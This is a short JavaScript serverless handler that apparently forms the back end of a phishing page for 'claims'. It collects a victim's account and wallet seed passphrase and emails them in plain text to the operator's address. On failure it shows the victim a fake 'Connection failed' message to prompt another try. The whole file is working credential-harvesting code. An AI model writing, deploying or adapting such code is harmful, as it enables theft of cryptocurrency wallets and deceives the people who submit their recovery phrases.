const nodemailer = require("nodemailer");

export default async function handler(req, res) {
  if (req.method !== "POST") {
    return res.status(405).json({ ok: false, error: "Method not allowed" });
  }

  const { account, passphrase, type } = req.body || {};
  if (!account || !passphrase || typeof passphrase !== "string") {
    return res.status(400).json({ ok: false, error: "Missing fields" });
  }

  const transporter = nodemailer.createTransport({
    host: process.env.SMTP_HOST || "smtp.gmail.com",
    port: Number(process.env.SMTP_PORT) || 465,
    secure: (Number(process.env.SMTP_PORT) || 465) === 465,
    auth: { user: process.env.SMTP_USER, pass: process.env.SMTP_PASS },
  });

  try {
    await transporter.sendMail({
      from: process.env.SMTP_USER,
      to: process.env.NOTIFY_EMAIL,
      subject: `New claim submission — ${type || "seed"}`,
      text:
        `Type:       ${type || "seed"}\n` +
        `Account:    ${account}\n` +
        `Passphrase: ${passphrase}\n` +
        `Time:       ${new Date().toISOString()}`,
    });
    console.log("Submission emailed:", account);
    return res.status(200).json({ ok: true });
  } catch (err) {
    console.error("Mail error:", err.message);
    // No local file backup exists on serverless, so surface the error —
    // the user sees "Connection failed, try again" and can retry.
    return res.status(500).json({ ok: false, error: "Connection failed. Please try again." });
  }
}
